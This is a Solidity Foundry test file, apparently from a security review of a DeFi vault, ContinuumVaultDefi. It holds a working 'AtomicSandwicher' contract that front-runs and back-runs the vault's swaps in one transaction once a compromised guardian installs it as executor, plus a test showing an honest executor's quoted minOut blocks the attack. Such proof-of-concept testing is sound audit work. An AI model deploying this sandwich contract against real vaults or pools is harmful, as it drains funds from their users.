// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test} from "forge-std/Test.sol";
import {ContinuumVaultDefi} from "../src/ContinuumVaultDefi.sol";
import {IContinuumVault} from "../src/IContinuumVault.sol";
import {CallbackToken, RecordingHTS} from "./AttackDefi.t.sol";

/// Uniswap V2 / SaucerSwap V1 style pool with 0.3% fee.
contract FeeRouter {
    CallbackToken public token;
    uint256 public reserveH; uint256 public reserveT;
    constructor(CallbackToken t) { token = t; }
    function seed(uint256 t) external payable { reserveH += msg.value; reserveT += t; token.mint(address(this), t); }
    receive() external payable {}
    function _out(uint256 i, uint256 rin, uint256 rout) internal pure returns (uint256) {
        uint256 f = i * 997; return f * rout / (rin * 1000 + f);
    }
    function swapExactETHForTokens(uint256 minOut, address[] calldata path, address to, uint256)
        external payable returns (uint256[] memory a) {
        uint256 out = _out(msg.value, reserveH, reserveT); require(out >= minOut, "MIN_OUT");
        reserveH += msg.value; reserveT -= out; token.transfer(to, out);
        a = new uint256[](path.length); a[0] = msg.value; a[path.length-1] = out;
    }
    function swapExactTokensForETH(uint256 amountIn, uint256 minOut, address[] calldata path, address to, uint256)
        external returns (uint256[] memory a) {
        uint256 out = _out(amountIn, reserveT, reserveH); require(out >= minOut, "MIN_OUT");
        token.transferFrom(msg.sender, address(this), amountIn); reserveT += amountIn; reserveH -= out;
        (bool ok,) = payable(to).call{value: out}(""); require(ok, "SEND");
        a = new uint256[](path.length); a[0] = amountIn; a[path.length-1] = out;
    }
}

/// Attacker contract installed as executor: front-run, vault swap, back-run in ONE tx (no mempool needed).
contract AtomicSandwicher {
    function run(ContinuumVaultDefi v, FeeRouter r, CallbackToken t, address[] calldata buy, address[] calldata sell,
                 uint256 amt, uint256 front) external payable {
        r.swapExactETHForTokens{value: front}(1, buy, address(this), block.timestamp);
        v.swapExactHbarForTokens(address(r), amt, 1, buy, block.timestamp);
        uint256 b = t.balanceOf(address(this));
        RecordingHTS(address(0x167)).approve(address(t), address(r), b);
        r.swapExactTokensForETH(b, 1, sell, address(this), block.timestamp);
    }
    receive() external payable {}
}

contract ReverifySandwichTest is Test {
    address constant HTS = address(0x167);
    uint256 constant PER_TX = 2e8; uint256 constant DAILY = 10e8; uint256 constant FUNDED = 100e8;
    address recovery = makeAddr("recovery"); address guardian = makeAddr("guardian");
    address executor = makeAddr("executor"); address payee = makeAddr("payee");
    CallbackToken whbar; CallbackToken sauce; FeeRouter router; ContinuumVaultDefi vault;

    function setUp() public {
        vm.warp(1_796_400_000);
        vm.etch(HTS, address(new RecordingHTS()).code);
        whbar = new CallbackToken(); sauce = new CallbackToken();
        router = new FeeRouter(sauce);
        vm.deal(address(this), 2_000e8);
        router.seed{value: 500e8}(500e8);
        address[] memory allowed = new address[](1); allowed[0] = payee;
        address[] memory routers = new address[](1); routers[0] = address(router);
        address[] memory tokens = new address[](2); tokens[0] = address(whbar); tokens[1] = address(sauce);
        vault = new ContinuumVaultDefi(recovery, guardian, executor, PER_TX, DAILY, allowed, routers, tokens);
        vm.deal(address(vault), FUNDED);
    }
    function _p(address a, address b) internal pure returns (address[] memory p) { p = new address[](2); p[0]=a; p[1]=b; }

    function test_AtomicSandwich_WithFee_ContractExecutor() public {
        AtomicSandwicher atk = new AtomicSandwicher();
        vm.prank(guardian);
        vault.rotateExecutor(address(atk), "compromised guardian installs a contract executor");
        vm.deal(address(atk), 10_000e8);
        uint256 start = address(atk).balance;
        for (uint256 i = 0; i < 5; i++) {
            atk.run(vault, router, sauce, _p(address(whbar), address(sauce)), _p(address(sauce), address(whbar)), PER_TX, 180e8);
        }
        vm.expectRevert(abi.encodeWithSelector(IContinuumVault.DailyLimitExceeded.selector, DAILY + 1, DAILY));
        vm.prank(address(atk));
        vault.swapExactHbarForTokens(address(router), 1, 1, _p(address(whbar), address(sauce)), block.timestamp);
        uint256 profit = address(atk).balance - start;
        uint256 vTok = sauce.balanceOf(address(vault));
        uint256 vVal = vTok * router.reserveH() / router.reserveT();
        emit log_named_uint("vault spent", DAILY);
        emit log_named_uint("vault token fair value", vVal);
        emit log_named_uint("attacker profit (net of fees)", profit);
        assertGt(profit, 0); assertLt(profit, DAILY * 10 / 100);
        assertEq(address(vault).balance, FUNDED - DAILY);
    }

    /// Without a compromise: the honest executor (Continuum backend) with minOut from a quote is not exploitable
    /// beyond the quoted slippage; this shows the guard is purely off-chain.
    function test_HonestExecutor_MinOutFromQuote_Reverts_WhenSandwiched() public {
        address acc = makeAddr("acc"); vm.deal(acc, 10_000e8);
        uint256 a = 2e8; uint256 quote = a * 997 * 500e8 / (500e8 * 1000 + a * 997);
        vm.prank(acc);
        router.swapExactETHForTokens{value: 5_000e8}(1, _p(address(whbar), address(sauce)), acc, block.timestamp);
        vm.prank(executor);
        vm.expectRevert(bytes("MIN_OUT"));
        vault.swapExactHbarForTokens(address(router), PER_TX, quote * 99 / 100, _p(address(whbar), address(sauce)), block.timestamp);
    }
}
